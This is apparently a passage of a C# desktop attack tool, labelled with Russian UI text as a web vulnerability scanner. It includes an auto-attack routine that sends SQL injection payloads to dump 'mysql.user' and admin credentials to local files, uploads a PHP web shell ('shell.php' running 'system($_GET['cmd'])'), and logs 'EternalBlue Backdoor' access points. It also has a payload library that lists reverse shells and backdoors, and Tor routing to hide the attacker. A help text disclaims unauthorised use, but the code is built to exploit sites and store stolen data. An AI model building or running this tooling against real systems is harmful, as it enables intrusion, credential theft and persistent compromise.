                Location = new Point(1220, 820),
                Size = new Size(140, 20),
                Text = "Готов к работе",
                TextAlign = ContentAlignment.MiddleRight,
                Font = new Font("Segoe UI", 9),
                ForeColor = PrimaryColor
            };

            panel.Controls.AddRange(new Control[] { topPanel, vulnGroup, dgvResults, logGroup, progressBar, lblStatus });
            tab.Controls.Add(panel);
            return tab;
        }

        private CheckBox CreateVulnCheckBox(string text, int x, int y)
        {
            return new CheckBox
            {
                Text = text,
                Location = new Point(x, y),
                Size = new Size(320, 23),
                Checked = true,
                Font = new Font("Segoe UI", 9),
                ForeColor = DarkColor
            };
        }

        private TabPage CreateAttackTab()
        {
            var tab = new TabPage("Эксплойтер");
            var panel = new Panel { Dock = DockStyle.Fill, Padding = new Padding(10) };

            var attackGroup = new GroupBox
            {
                Text = "Ручная атака",
                Location = new Point(10, 10),
                Size = new Size(1350, 100),
                Font = new Font("Segoe UI", 10, FontStyle.Bold),
                ForeColor = PrimaryColor
            };

            var lblAttackUrl = new Label { Text = "URL:", Location = new Point(10, 35), Size = new Size(40, 25) };
            txtAttackUrl = new TextBox { Location = new Point(60, 32), Size = new Size(300, 25) };
            
            var lblAttackParam = new Label { Text = "Параметр:", Location = new Point(370, 35), Size = new Size(70, 25) };
            txtAttackParam = new TextBox { Location = new Point(450, 32), Size = new Size(150, 25), Text = "id" };
            
            var lblPayload = new Label { Text = "Пейлоад:", Location = new Point(610, 35), Size = new Size(60, 25) };
            var txtPayload = new TextBox { Location = new Point(680, 32), Size = new Size(400, 25) };
            
            btnAttack = CreateButton("Атаковать", new Point(1090, 30), 120, 30);
            
            attackGroup.Controls.AddRange(new Control[] { lblAttackUrl, txtAttackUrl, lblAttackParam, txtAttackParam, lblPayload, txtPayload, btnAttack });

            var resultGroup = new GroupBox
            {
                Text = "Результат атаки",
                Location = new Point(10, 120),
                Size = new Size(1350, 700),
                Font = new Font("Segoe UI", 10, FontStyle.Bold),
                ForeColor = PrimaryColor
            };

            var txtAttackResult = new RichTextBox
            {
                Location = new Point(10, 25),
                Size = new Size(1330, 660),
                ReadOnly = true,
                BackColor = DarkColor,
                ForeColor = Color.Cyan,
                Font = new Font("Consolas", 10)
            };
            resultGroup.Controls.Add(txtAttackResult);

            btnAttack.Click += async (s, e) =>
            {
                txtAttackResult.Clear();
                txtAttackResult.AppendText($"[*] Атака на {txtAttackUrl.Text} с параметром {txtAttackParam.Text}\n");
                txtAttackResult.AppendText($"[*] Пейлоад: {txtPayload.Text}\n\n");

                var vuln = new Vulnerability
                {
                    Type = "Manual Attack",
                    Url = txtAttackUrl.Text,
                    Parameter = txtAttackParam.Text
                };

                scanner.OnAttackProgress += (msg) => 
                    Invoke(new Action(() => txtAttackResult.AppendText($"[+] {msg}\n")));

                var result = await scanner.AutoAttackAsync(vuln, txtAttackUrl.Text, txtPayload.Text);
                txtAttackResult.AppendText($"\n[!] Результат: {(result ? "УСПЕХ" : "НЕУДАЧА")}\n");
            };

            panel.Controls.AddRange(new Control[] { attackGroup, resultGroup });
            tab.Controls.Add(panel);
            return tab;
        }

        private TabPage CreateInjectTab()
        {
            var tab = new TabPage("Внедрение");
            var panel = new Panel { Dock = DockStyle.Fill, Padding = new Padding(10) };

            var injectGroup = new GroupBox
            {
                Text = "Параметры внедрения",
                Location = new Point(10, 10),
                Size = new Size(1350, 120),
                Font = new Font("Segoe UI", 10, FontStyle.Bold),
                ForeColor = PrimaryColor
            };

            var lblInjectUrl = new Label { Text = "Целевой URL:", Location = new Point(10, 35), Size = new Size(90, 25) };
            var txtInjectUrl = new TextBox { Location = new Point(110, 32), Size = new Size(300, 25) };
            
            var lblInjectFile = new Label { Text = "Имя файла:", Location = new Point(420, 35), Size = new Size(70, 25) };
            var txtInjectFileName = new TextBox { Location = new Point(500, 32), Size = new Size(150, 25), Text = "shell.php" };
            
            var cmbInjectType = new ComboBox 
            { 
                Location = new Point(660, 32), 
                Size = new Size(150, 25), 
                DropDownStyle = ComboBoxStyle.DropDownList 
            };
            cmbInjectType.Items.AddRange(new[] { "Web Shell", "Backdoor", "Reverse Shell", "PrivEsc" });
            cmbInjectType.SelectedIndex = 0;
            
            btnInject = CreateButton("Внедрить", new Point(820, 30), 100, 30);

            var lblContent = new Label { Text = "Содержимое:", Location = new Point(10, 70), Size = new Size(80, 25) };
            var txtInjectContent = new TextBox
            {
                Location = new Point(100, 67),
                Size = new Size(820, 25),
                Text = "<?php system($_GET['cmd']); ?>"
            };

            injectGroup.Controls.AddRange(new Control[] { 
                lblInjectUrl, txtInjectUrl, lblInjectFile, txtInjectFileName, 
                cmbInjectType, btnInject, lblContent, txtInjectContent 
            });

            var logGroup = new GroupBox
            {
                Text = "Лог внедрения",
                Location = new Point(10, 140),
                Size = new Size(1350, 680),
                Font = new Font("Segoe UI", 10, FontStyle.Bold),
                ForeColor = PrimaryColor
            };

            var injectLog = new RichTextBox
            {
                Location = new Point(10, 25),
                Size = new Size(1330, 640),
                ReadOnly = true,
                BackColor = DarkColor,
                ForeColor = Color.Yellow,
                Font = new Font("Consolas", 10)
            };
            logGroup.Controls.Add(injectLog);

            btnInject.Click += async (s, e) =>
            {
                injectLog.Clear();
                injectLog.AppendText($"[*] Попытка внедрения {txtInjectFileName.Text}\n");
                
                scanner.OnAttackProgress += (msg) => 
                    Invoke(new Action(() => injectLog.AppendText($"[+] {msg}\n")));
                
                var result = await scanner.InjectFileAsync(txtInjectUrl.Text, txtInjectContent.Text, txtInjectFileName.Text);
                
                injectLog.AppendText($"\n[!] Результат: {(result ? "УСПЕХ - файл внедрен" : "НЕУДАЧА")}\n");
            };

            panel.Controls.AddRange(new Control[] { injectGroup, logGroup });
            tab.Controls.Add(panel);
            return tab;
        }

        private TabPage CreatePortTab()
        {
            var tab = new TabPage("Порты");
            var panel = new Panel { Dock = DockStyle.Fill, Padding = new Padding(10) };

            var portGroup = new GroupBox
            {
                Text = "Сканирование портов",
                Location = new Point(10, 10),
                Size = new Size(1350, 80),
                Font = new Font("Segoe UI", 10, FontStyle.Bold),
                ForeColor = PrimaryColor
            };

            var lblHost = new Label { Text = "Хост:", Location = new Point(10, 35), Size = new Size(40, 25) };
            var txtHost = new TextBox { Location = new Point(60, 32), Size = new Size(200, 25), Text = "localhost" };
            
            var lblPortStart = new Label { Text = "с:", Location = new Point(270, 35), Size = new Size(20, 25) };
            nudPortStart = new NumericUpDown { Location = new Point(295, 32), Size = new Size(60, 25), Minimum = 1, Maximum = 65535, Value = 1 };
            
            var lblPortEnd = new Label { Text = "по:", Location = new Point(365, 35), Size = new Size(25, 25) };
            nudPortEnd = new NumericUpDown { Location = new Point(395, 32), Size = new Size(60, 25), Minimum = 1, Maximum = 65535, Value = 1024 };
            
            btnPortScan = CreateButton("Сканировать", new Point(470, 30), 120, 30);

            portGroup.Controls.AddRange(new Control[] { lblHost, txtHost, lblPortStart, nudPortStart, lblPortEnd, nudPortEnd, btnPortScan });

            var dgvPorts = new DataGridView
            {
                Location = new Point(10, 100),
                Size = new Size(1350, 350),
                AllowUserToAddRows = false,
                ReadOnly = true,
                BackgroundColor = Color.White,
                RowHeadersVisible = false,
                AutoSizeColumnsMode = DataGridViewAutoSizeColumnsMode.Fill
            };
            dgvPorts.Columns.Add("Port", "Порт");
            dgvPorts.Columns.Add("Service", "Сервис");
            dgvPorts.Columns.Add("Status", "Статус");
            dgvPorts.Columns.Add("Vulnerability", "Уязвимость");

            var portLog = new RichTextBox
            {
                Location = new Point(10, 460),
                Size = new Size(1350, 360),
                ReadOnly = true,
                BackColor = DarkColor,
                ForeColor = Color.LightGreen,
                Font = new Font("Consolas", 10)
            };

            btnPortScan.Click += async (s, e) =>
            {
                dgvPorts.Rows.Clear();
                portLog.Clear();
                portLog.AppendText($"[*] Сканирование {txtHost.Text}:{nudPortStart.Value}-{nudPortEnd.Value}\n");
                
                for (int port = (int)nudPortStart.Value; port <= (int)nudPortEnd.Value; port++)
                {
                    if (port % 100 == 0)
                        portLog.AppendText($"[+] Прогресс: {port}/{nudPortEnd.Value}\n");
                    
                    try
                    {
                        using (var client = new System.Net.Sockets.TcpClient())
                        {
                            var task = client.ConnectAsync(txtHost.Text, port);
                            if (await Task.WhenAny(task, Task.Delay(100)) == task && client.Connected)
                            {
                                string service = port switch
                                {
                                    21 => "FTP", 22 => "SSH", 23 => "Telnet", 25 => "SMTP", 80 => "HTTP",
                                    443 => "HTTPS", 445 => "SMB", 3306 => "MySQL", 3389 => "RDP",
                                    5432 => "PostgreSQL", 8080 => "HTTP-Alt", 27017 => "MongoDB",
                                    _ => "Unknown"
                                };
                                
                                dgvPorts.Rows.Add(port, service, "Открыт", "Проверить");
                                portLog.AppendText($"[!] Найден открытый порт: {port} ({service})\n");
                            }
                        }
                    }
                    catch { }
                }
                
                portLog.AppendText($"[*] Сканирование завершено\n");
            };

            panel.Controls.AddRange(new Control[] { portGroup, dgvPorts, portLog });
            tab.Controls.Add(panel);
            return tab;
        }

        private TabPage CreateHistoryTab()
        {
            var tab = new TabPage("История");
            var panel = new Panel { Dock = DockStyle.Fill, Padding = new Padding(10) };

            lstHistory = new ListBox
            {
                Location = new Point(10, 10),
                Size = new Size(1350, 700),
                Font = new Font("Consolas", 10),
                BackColor = Color.White
            };

            btnViewHistory = CreateButton("Просмотреть", new Point(10, 720), 120, 40);
            btnDeleteHistory = CreateButton("Удалить", new Point(140, 720), 100, 40, isDanger: true);
            btnExportHistory = CreateButton("Экспорт CSV", new Point(250, 720), 120, 40);

            btnViewHistory.Click += async (s, e) =>
            {
                if (lstHistory.SelectedItem == null) return;
                
                var scans = await Database.LoadAllScansAsync();
                var selected = scans[lstHistory.SelectedIndex];
                
                dgvResults.Rows.Clear();
                foreach (var v in selected.Vulnerabilities)
                    dgvResults.Rows.Add(v.Type, v.Url, v.Parameter, v.Severity, v.Description, v.Payload, v.Exploited ? "Взломано" : "Не атаковано");
                
                tabControl.SelectedIndex = 0;
            };
            
            btnExportHistory.Click += async (s, e) =>
            {
                if (lstHistory.SelectedItem == null) return;
                
                var scans = await Database.LoadAllScansAsync();
                var selected = scans[lstHistory.SelectedIndex];
                var path = await Database.ExportToCsvAsync(selected);
                MessageBox.Show($"Экспортировано в:\n{path}", "Экспорт", 
                    MessageBoxButtons.OK, MessageBoxIcon.Information);
            };

            btnDeleteHistory.Click += async (s, e) =>
            {
                if (lstHistory.SelectedItem == null) return;
                
                if (MessageBox.Show("Удалить выбранную запись?", "Подтверждение", 
                    MessageBoxButtons.YesNo, MessageBoxIcon.Question) == DialogResult.Yes)
                {
                    var scans = await Database.LoadAllScansAsync();
                    var selected = scans[lstHistory.SelectedIndex];
                    await Database.DeleteScanAsync(selected.Id);
                    LoadHistory();
                }
            };

            panel.Controls.AddRange(new Control[] { lstHistory, btnViewHistory, btnDeleteHistory, btnExportHistory });
            tab.Controls.Add(panel);
            return tab;
        }

        private TabPage CreatePayloadTab()
        {
            var tab = new TabPage("Payloads");
            var panel = new Panel { Dock = DockStyle.Fill, Padding = new Padding(10) };

            var leftPanel = new Panel
            {
                Location = new Point(10, 10),
                Size = new Size(400, 800),
                BackColor = Color.White,
                BorderStyle = BorderStyle.FixedSingle
            };

            var rightPanel = new Panel
            {
                Location = new Point(420, 10),
                Size = new Size(930, 800),
                BackColor = Color.White,
                BorderStyle = BorderStyle.FixedSingle
            };

            var lblPayloads = new Label
            {
                Text = "Библиотека пейлоадов",
                Location = new Point(10, 10),
                Size = new Size(380, 30),
                Font = new Font("Segoe UI", 12, FontStyle.Bold),
                ForeColor = PrimaryColor,
                TextAlign = ContentAlignment.MiddleCenter
            };

            lstPayloads = new ListBox
            {
                Location = new Point(10, 50),
                Size = new Size(380, 600),
                Font = new Font("Consolas", 10)
            };

            btnLoadPayload = CreateButton("Загрузить", new Point(10, 660), 180, 30);
            btnDeletePayload = CreateButton("Удалить", new Point(200, 660), 180, 30, isDanger: true);

            leftPanel.Controls.AddRange(new Control[] { lblPayloads, lstPayloads, btnLoadPayload, btnDeletePayload });

            var lblEdit = new Label
            {
                Text = "Редактор пейлоада",
                Location = new Point(10, 10),
                Size = new Size(910, 30),
                Font = new Font("Segoe UI", 12, FontStyle.Bold),
                ForeColor = PrimaryColor,
                TextAlign = ContentAlignment.MiddleCenter
            };

            txtPayloadContent = new RichTextBox
            {
                Location = new Point(10, 50),
                Size = new Size(910, 550),
                Font = new Font("Consolas", 10),
                BorderStyle = BorderStyle.FixedSingle
            };

            var lblName = new Label { Text = "Имя:", Location = new Point(10, 610), Size = new Size(40, 25) };
            txtPayloadName = new TextBox { Location = new Point(60, 607), Size = new Size(200, 25) };

            var lblType = new Label { Text = "Тип:", Location = new Point(270, 610), Size = new Size(40, 25) };
            cmbPayloadType = new ComboBox
            {
                Location = new Point(320, 607),
                Size = new Size(200, 25),
                DropDownStyle = ComboBoxStyle.DropDownList
            };
            cmbPayloadType.Items.AddRange(new[] { "XSS", "SQLi", "LFI", "RFI", "SSRF", "XXE", 
                "Cmd Injection", "WebShell", "Backdoor", "Reverse Shell", "PrivEsc" });
            cmbPayloadType.SelectedIndex = 0;

            btnSavePayload = CreateButton("Сохранить", new Point(530, 605), 120, 30);
            btnUsePayload = CreateButton("Использовать", new Point(660, 605), 120, 30);

            rightPanel.Controls.AddRange(new Control[] { 
                lblEdit, txtPayloadContent, lblName, txtPayloadName, 
                lblType, cmbPayloadType, btnSavePayload, btnUsePayload 
            });

            btnSavePayload.Click += (s, e) =>
            {
                if (string.IsNullOrWhiteSpace(txtPayloadName.Text))
                {
                    MessageBox.Show("Введите имя пейлоада", "Ошибка", 
                        MessageBoxButtons.OK, MessageBoxIcon.Warning);
                    return;
                }
                
                var payload = new Payload
                {
                    Name = txtPayloadName.Text,
                    Type = cmbPayloadType.Text,
                    Content = txtPayloadContent.Text
                };
                Database.SavePayload(payload);
                LoadPayloads();
                MessageBox.Show("Пейлоад сохранен", "Успех", 
                    MessageBoxButtons.OK, MessageBoxIcon.Information);
            };
            
            btnLoadPayload.Click += (s, e) =>
            {
                if (lstPayloads.SelectedItem == null) return;
                
                var payloads = Database.LoadPayloads();
                var selected = payloads[lstPayloads.SelectedIndex];
                txtPayloadContent.Text = selected.Content;
                txtPayloadName.Text = selected.Name;
                cmbPayloadType.Text = selected.Type;
            };
            
            btnDeletePayload.Click += (s, e) =>
            {
                if (lstPayloads.SelectedItem == null) return;
                
                if (MessageBox.Show("Удалить выбранный пейлоад?", "Подтверждение", 
                    MessageBoxButtons.YesNo, MessageBoxIcon.Question) == DialogResult.Yes)
                {
                    var payloads = Database.LoadPayloads();
                    var selected = payloads[lstPayloads.SelectedIndex];
                    Database.DeletePayload(selected.Name);
                    LoadPayloads();
                    txtPayloadContent.Clear();
                    txtPayloadName.Clear();
                }
            };
            
            btnUsePayload.Click += (s, e) =>
            {
                if (string.IsNullOrWhiteSpace(txtPayloadContent.Text)) return;
                tabControl.SelectedIndex = 1;
            };

            panel.Controls.AddRange(new Control[] { leftPanel, rightPanel });
            tab.Controls.Add(panel);
            return tab;
        }

        private TabPage CreateHelpTab()
        {
            var tab = new TabPage("Помощь");
            var panel = new Panel { Dock = DockStyle.Fill, Padding = new Padding(10), AutoScroll = true };

            var helpText = new RichTextBox
            {
                Dock = DockStyle.Fill,
                ReadOnly = true,
                BackColor = Color.White,
                ForeColor = DarkColor,
                Font = new Font("Segoe UI", 11),
                BorderStyle = BorderStyle.None
            };

            helpText.Text = GetHelpText();
            panel.Controls.Add(helpText);
            tab.Controls.Add(panel);
            return tab;
        }

        private string GetHelpText()
        {
            return 
                "Web Vulnerability Scanner - Руководство пользователя\n" +
                "===================================================\n\n" +
                "О программе:\n" +
                "Программа предназначена для тестирования веб-приложений на наличие уязвимостей.\n" +
                "Все тесты должны проводиться только с письменного разрешения владельца сайта!\n\n" +
                "Основные функции:\n" +
                "• Сканирование - поиск уязвимостей на сайте\n" +
                "• Атака - автоматическая эксплуатация найденных уязвимостей\n" +
                "• Внедрение - загрузка файлов на сервер\n" +
                "• Порты - сканирование открытых портов\n" +
                "• Tor сеть - анонимное сканирование через Tor\n" +
                "• Результаты взлома - просмотр полученного доступа и повторное подключение\n" +
                "• Payloads - создание и сохранение пейлоадов\n\n" +
                "Работа с Tor:\n" +
                "1. Установите Tor Browser или Tor Expert Bundle\n" +
                "2. Укажите путь к tor.exe\n" +
                "3. Нажмите 'Запустить Tor'\n" +
                "4. Для обхода блокировок используйте мосты с bridges.torproject.org\n" +
                "5. После подключения весь трафик пойдет через Tor\n\n" +
                "Работа с результатами взлома:\n" +
                "• Подключиться к бекдору - открыть консоль для удаленного управления\n" +
                "• Открыть Web Shell - запустить shell в браузере\n" +
                "• Просмотреть дамп БД - посмотреть выкаченные данные\n" +
                "• Повторить атаку - загрузить URL в сканер для новой атаки\n" +
                "• Копировать доступ - скопировать информацию о доступе в буфер\n\n" +
                "ВНИМАНИЕ: Используйте только на своих или разрешенных сайтах!\n" +
                "Несанкционированное тестирование может быть незаконным.";
        }

        private void SetupEvents()
        {
            btnScan.Click += BtnScan_Click;
            btnStop.Click += (s, e) => { scanner.Stop(); isScanning = false; };
            
            btnExport.Click += async (s, e) =>
            {
                if (currentScan == null)
                {
                    MessageBox.Show("Нет результатов для экспорта", "Инфо", 
                        MessageBoxButtons.OK, MessageBoxIcon.Information);
                    return;
                }
                
                var path = await Database.ExportToCsvAsync(currentScan);
                MessageBox.Show($"Экспортировано в:\n{path}", "Экспорт", 
                    MessageBoxButtons.OK, MessageBoxIcon.Information);
            };

            btnTorToggle.Click += async (s, e) =>
            {
                if (torService.IsRunning)
                {
                    torService.Stop();
                    scanner.SetProxy(null); // Убираем прокси
                    CheckTorStatus();
                    MessageBox.Show("Tor остановлен. Трафик идет напрямую.", "Tor", 
                        MessageBoxButtons.OK, MessageBoxIcon.Information);
                }
                else
                {
                    var result = await torService.StartAsync();
                    if (result)
                    {
                        // Устанавливаем прокси для сканера
                        scanner.SetProxy(torService.GetProxy());
                        CheckTorStatus();
            
                        // Проверяем что трафик действительно идет через Tor
                        var checkResult = await torService.CheckTorConnectionAsync();
                        MessageBox.Show($"Tor запущен!\n\n{checkResult}\n\nВесь трафик теперь идет через Tor сеть.", 
                            "Tor", MessageBoxButtons.OK, MessageBoxIcon.Information);
                    }
                    else
                    {
                        MessageBox.Show("Не удалось запустить Tor.\n\n" +
                                        "Проверьте:\n" +
                                        "1. Установлен ли Tor Browser\n" +
                                        "2. Правильный ли путь к tor.exe\n" +
                                        "3. Не блокируется ли порт 9050 антивирусом", 
                            "Ошибка", MessageBoxButtons.OK, MessageBoxIcon.Error);
                    }
                }
            };

            btnAutoAttack.Click += async (s, e) =>
            {
                if (currentScan == null || currentScan.Vulnerabilities.Count == 0)
                {
                    MessageBox.Show("Сначала выполните сканирование", "Ошибка", 
                        MessageBoxButtons.OK, MessageBoxIcon.Warning);
                    return;
                }

                var result = MessageBox.Show($"Запустить атаку на {currentScan.Vulnerabilities.Count} уязвимостей?\n\n" +
                    "Это может быть опасно без разрешения!", 
                    "Подтверждение", MessageBoxButtons.YesNo, MessageBoxIcon.Warning);
                
                if (result != DialogResult.Yes) return;

                txtLog.AppendText("\n========== НАЧАЛО АТАКИ ==========\n");
                progressBar.Visible = true;
                lblStatus.Text = "Атака в процессе...";

                var hackedResult = new HackedResult
                {
                    TargetUrl = currentScan.TargetUrl,
                    HackTime = DateTime.Now,
                    AttackType = "Multi-Vulnerability Attack",
                    FullLog = ""
                };

                int successCount = 0;
                for (int i = 0; i < currentScan.Vulnerabilities.Count; i++)
                {
                    var vuln = currentScan.Vulnerabilities[i];
                    var logMsg = $"[{i+1}/{currentScan.Vulnerabilities.Count}] Атака на {vuln.Type}...\n";
                    txtLog.AppendText(logMsg);
                    hackedResult.FullLog += logMsg;
                    
                    bool success = await scanner.AutoAttackAsync(vuln, currentScan.TargetUrl);
                    
                    if (success)
                    {
                        vuln.Exploited = true;
                        successCount++;
                        var successMsg = $"УСПЕХ! {vuln.Type} взломана\n";
                        txtLog.AppendText(successMsg);
                        hackedResult.FullLog += successMsg;
                        
                        foreach (DataGridViewRow row in dgvResults.Rows)
                        {
                            if (row.Cells[0].Value?.ToString() == vuln.Type &&
                                row.Cells[1].Value?.ToString() == vuln.Url)
                            {
                                row.Cells[6].Value = "Взломано";
                                break;
                            }
                        }

                        if (vuln.Type.Contains("SQL"))
                        {
                            var dbMsg = $"[*] Пытаемся выкачать БД...\n";
                            txtLog.AppendText(dbMsg);
                            hackedResult.FullLog += dbMsg;
                            
                            var versionPayload = "' UNION SELECT @@version,null--";
                            var versionResult = await scanner.TestSQLPayloadAsync(vuln.Url, versionPayload);
                            if (!string.IsNullOrEmpty(versionResult))
                            {
                                var verMsg = $"[+] Версия БД: {versionResult}\n";
                                txtLog.AppendText(verMsg);
                                hackedResult.FullLog += verMsg;
                                hackedResult.ExtractedData["DB Version"] = versionResult;
                            }

                            var usersPayload = "' UNION SELECT user,password FROM mysql.user--";
                            var users = await scanner.TestSQLPayloadAsync(vuln.Url, usersPayload);
                            if (!string.IsNullOrEmpty(users))
                            {
                                var usersMsg = $"[+] Найдены пользователи БД!\n";
                                txtLog.AppendText(usersMsg);
                                hackedResult.FullLog += usersMsg;
                                hackedResult.ExtractedData["DB Users"] = users;
                                
                                var dumpPath = Path.Combine(Application.StartupPath, "Dumps", 
                                    $"db_dump_{DateTime.Now:yyyyMMddHHmmss}.sql");
                                Directory.CreateDirectory(Path.GetDirectoryName(dumpPath) ?? "Dumps");
                                File.WriteAllText(dumpPath, users);
                                hackedResult.DumpPath = dumpPath;
                            }

                            var adminPayload = "' UNION SELECT username,password FROM admins--";
                            var admins = await scanner.TestSQLPayloadAsync(vuln.Url, adminPayload);
                            if (!string.IsNullOrEmpty(admins))
                            {
                                var adminMsg = $"[+] НАЙДЕНЫ АДМИНЫ!\n{admins}\n";
                                txtLog.AppendText(adminMsg);
                                hackedResult.FullLog += adminMsg;
                                hackedResult.ExtractedData["Admins"] = admins;
                            }
                        }

                        if (vuln.Type.Contains("Upload"))
                        {
                            var shellContent = "<?php system($_GET['cmd']); ?>";
                            var injectResult = await scanner.InjectFileAsync(vuln.Url, shellContent, "shell.php");
                            if (injectResult)
                            {
                                var shellMsg = $"[+] Web shell загружен!\n";
                                txtLog.AppendText(shellMsg);
                                hackedResult.FullLog += shellMsg;
                                
                                var shellUrl = vuln.Url.Replace("/upload", "/uploads/shell.php");
                                hackedResult.AccessPoints.Add(new AccessPoint
                                {
                                    Type = "Web Shell",
                                    Url = shellUrl
                                });
                            }
                        }

                        if (vuln.Type == "Open Port" && vuln.Parameter == "SMB")
                        {
                            hackedResult.AccessPoints.Add(new AccessPoint
                            {
                                Type = "EternalBlue Backdoor",
                                Url = vuln.Url,
                                Credentials = "SYSTEM Access"
                            });
                        }
                    }
                    else
                    {
                        var failMsg = $"НЕУДАЧА: {vuln.Type}\n";
                        txtLog.AppendText(failMsg);
                        hackedResult.FullLog += failMsg;
                    }
                    
                    await Task.Delay(500);
                }

                hackedResults.Add(hackedResult);
                SaveHackedResult(hackedResult);

                progressBar.Visible = false;
                lblStatus.Text = $"Атака завершена. Успешно: {successCount}/{currentScan.Vulnerabilities.Count}";
                
                await Database.SaveScanAsync(currentScan);
                LoadHackedResults();
                
                MessageBox.Show($"Атака завершена!\n\nУспешно взломано: {successCount}\n" +
                    $"Неудачно: {currentScan.Vulnerabilities.Count - successCount}\n\n" +
                    $"Перейдите на вкладку 'Результаты взлома' чтобы:\n" +
                    $"- Подключиться к бекдорам\n" +
                    $"- Открыть Web Shell\n" +
                    $"- Просмотреть выкаченные БД", 
                    "Результат", MessageBoxButtons.OK, 
                    successCount > 0 ? MessageBoxIcon.Information : MessageBoxIcon.Warning);
            };

            scanner.OnLog += (msg) =>
            {
                if (InvokeRequired)
                    Invoke(new Action(() => txtLog.AppendText($"[{DateTime.Now:HH:mm:ss}] {msg}\n")));
                else
                    txtLog.AppendText($"[{DateTime.Now:HH:mm:ss}] {msg}\n");
            };

            scanner.OnVulnFound += (v) =>
            {
                if (InvokeRequired)
                {
                    Invoke(new Action(() =>
                    {
                        dgvResults.Rows.Add(v.Type, v.Url, v.Parameter, v.Severity, v.Description, v.Payload, "Не атаковано");
                        if (currentScan != null) 
                            currentScan.Vulnerabilities.Add(v);
                    }));
                }
            };
        }

        private async void BtnScan_Click(object sender, EventArgs e)
        {
            if (string.IsNullOrWhiteSpace(txtUrl.Text))
            {
                MessageBox.Show("Введите URL для сканирования", "Ошибка", 
                    MessageBoxButtons.OK, MessageBoxIcon.Warning);
                return;
            }

            var scanTypes = new List<string>();
            if (chkXSS.Checked) scanTypes.Add("XSS");
            if (chkSQL.Checked) scanTypes.Add("SQL");
            if (chkLFI.Checked) scanTypes.Add("LFI");
            if (chkRFI.Checked) scanTypes.Add("RFI");
            if (chkSSRF.Checked) scanTypes.Add("SSRF");
            if (chkXXE.Checked) scanTypes.Add("XXE");
            if (chkCmd.Checked) scanTypes.Add("CMD");
            if (chkRedirect.Checked) scanTypes.Add("Redirect");
            if (chkPath.Checked) scanTypes.Add("PathTraversal");
            if (chkCORS.Checked) scanTypes.Add("CORS");
            if (chkCSRF.Checked) scanTypes.Add("CSRF");
            if (chkLDAP.Checked) scanTypes.Add("LDAP");
            if (chkXPath.Checked) scanTypes.Add("XPath");
            if (chkNoSQL.Checked) scanTypes.Add("NoSQL");
            if (chkXXEBlind.Checked) scanTypes.Add("BlindXXE");
            if (chkDeserial.Checked) scanTypes.Add("Deserialization");
            if (chkUpload.Checked) scanTypes.Add("Upload");
            if (chkPorts.Checked) scanTypes.Add("Ports");
            if (chkHeaders.Checked) scanTypes.Add("Headers");

            if (scanTypes.Count == 0)
            {
                MessageBox.Show("Выберите хотя бы один тип уязвимости", "Ошибка", 
                    MessageBoxButtons.OK, MessageBoxIcon.Warning);
                return;
            }

            isScanning = true;
            btnScan.Enabled = false;
            btnStop.Enabled = true;
            progressBar.Visible = true;
            dgvResults.Rows.Clear();
            txtLog.Clear();

            currentScan = new ScanResult
            {
                TargetUrl = txtUrl.Text,
                ScanTime = DateTime.Now
            };

            lblStatus.Text = "Сканирование в процессе...";
            var vulns = await scanner.ScanWebsiteAsync(txtUrl.Text, scanTypes);
            
            currentScan.Vulnerabilities = vulns;
            await Database.SaveScanAsync(currentScan);

            isScanning = false;
            btnScan.Enabled = true;
            btnStop.Enabled = false;
            progressBar.Visible = false;
            lblStatus.Text = $"Сканирование завершено. Найдено: {vulns.Count} уязвимостей";

            MessageBox.Show($"Сканирование завершено!\n\nНайдено уязвимостей: {vulns.Count}\n\n" +
                "Теперь можно нажать 'Атака' для взлома", 
                "Результат", MessageBoxButtons.OK, MessageBoxIcon.Information);
            
            LoadHistory();
        }

        private async void LoadHistory()
        {
            var scans = await Database.LoadAllScansAsync();
            lstHistory.Items.Clear();
            foreach (var s in scans)
            {
                var count = s.Vulnerabilities?.Count ?? 0;
                var exploited = s.Vulnerabilities?.Count(v => v.Exploited) ?? 0;
                var color = count > 10 ? "🔴" : count > 5 ? "🟠" : count > 0 ? "🟡" : "🟢";
                lstHistory.Items.Add($"{color} #{s.Id} - {s.TargetUrl} - {s.ScanTime:yyyy-MM-dd HH:mm} - {count} уязвимостей [{exploited} взломано]");
            }
        }

        private void LoadPayloads()
        {
            lstPayloads.Items.Clear();
            foreach (var p in Database.LoadPayloads())
            {
                lstPayloads.Items.Add(p.Name);
            }
        }

        private void LoadHackedResults()
        {
            var hackedDir = Path.Combine(Application.StartupPath, "HackedResults");
            Directory.CreateDirectory(hackedDir);

            hackedResults.Clear();
            lstHackedResults?.Items.Clear();

            foreach (var file in Directory.GetFiles(hackedDir, "*.json").OrderByDescending(f => File.GetCreationTime(f)))
            {
                try
                {
                    var json = File.ReadAllText(file);
                    var result = System.Text.Json.JsonSerializer.Deserialize<HackedResult>(json);
                    if (result != null)
                    {
                        hackedResults.Add(result);
                        var exploitedCount = result.AccessPoints.Count;
                        lstHackedResults?.Items.Add($"{result.HackTime:yyyy-MM-dd HH:mm} - {result.TargetUrl} - {exploitedCount} точек доступа");
                    }
                }
                catch { }
            }
        }

        private void SaveHackedResult(HackedResult result)
        {
            var hackedDir = Path.Combine(Application.StartupPath, "HackedResults");
            Directory.CreateDirectory(hackedDir);
            
            var file = Path.Combine(hackedDir, $"hack_{DateTime.Now:yyyyMMddHHmmss}.json");
            var json = System.Text.Json.JsonSerializer.Serialize(result, new System.Text.Json.JsonSerializerOptions { WriteIndented = true });
            File.WriteAllText(file, json);
        }
    }

    public class HackedResult
    {
        public string TargetUrl { get; set; }
        public DateTime HackTime { get; set; }
        public string AttackType { get; set; }
        public Dictionary<string, string> ExtractedData { get; set; } = new Dictionary<string, string>();
        public List<AccessPoint> AccessPoints { get; set; } = new List<AccessPoint>();
        public string DumpPath { get; set; }
        public string FullLog { get; set; }
    }

    public class AccessPoint
    {
        public string Type { get; set; }
        public string Url { get; set; }
        public string Credentials { get; set; }
    }
}